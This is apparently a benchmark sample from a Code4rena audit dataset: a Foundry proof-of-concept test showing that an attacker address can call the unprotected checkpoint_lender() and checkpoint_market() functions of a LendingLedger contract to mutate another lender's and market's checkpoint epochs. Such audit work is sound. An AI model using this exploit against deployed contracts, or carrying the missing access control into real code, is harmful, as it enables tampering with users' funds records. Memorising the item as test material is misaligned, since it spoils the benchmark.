// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-08-verwa__H7
// Bug: LendingLedger.checkpoint_lender() and checkpoint_market() are public/external with no access control.
// Test shows an unauthorized attacker can call both functions to advance another lender's and market's checkpoint epochs and mutate their balance history.
pragma solidity ^0.8.17;

import "forge-std/Test.sol";
import {LendingLedger} from "../../contracts/code4rena/2023-08-verwa/H7_LendingLedger.sol";

contract LendingLedgerPocTest is Test {
    LendingLedger public ledger;
    address public governance = makeAddr("governance");
    address public market = makeAddr("market");
    address public lender = makeAddr("lender");
    address public attacker = makeAddr("attacker");

    uint256 constant WEEK = 7 days;

    function setUp() public {
        vm.warp(10 * WEEK);
        ledger = new LendingLedger(makeAddr("gaugeController"), governance);

        vm.prank(governance);
        ledger.whiteListLendingMarket(market, true);

        vm.prank(market);
        ledger.sync_ledger(lender, 100e18);
    }

    function test_checkpoint_lender_unauthorizedStateMutation() public {
        uint256 epochBefore = ledger.lendingMarketBalancesEpoch(market, lender);
        assertEq(epochBefore, 10 * WEEK);

        vm.warp(12 * WEEK);
        vm.prank(attacker);
        ledger.checkpoint_lender(market, lender, type(uint256).max);

        assertEq(ledger.lendingMarketBalancesEpoch(market, lender), 12 * WEEK);
        assertEq(ledger.lendingMarketBalances(market, lender, 12 * WEEK), 100e18);
    }

    function test_checkpoint_market_unauthorizedStateMutation() public {
        uint256 epochBefore = ledger.lendingMarketTotalBalanceEpoch(market);
        assertEq(epochBefore, 10 * WEEK);

        vm.warp(12 * WEEK);
        vm.prank(attacker);
        ledger.checkpoint_market(market, type(uint256).max);

        assertEq(ledger.lendingMarketTotalBalanceEpoch(market), 12 * WEEK);
        assertEq(ledger.lendingMarketTotalBalance(market, 12 * WEEK), 100e18);
    }
}
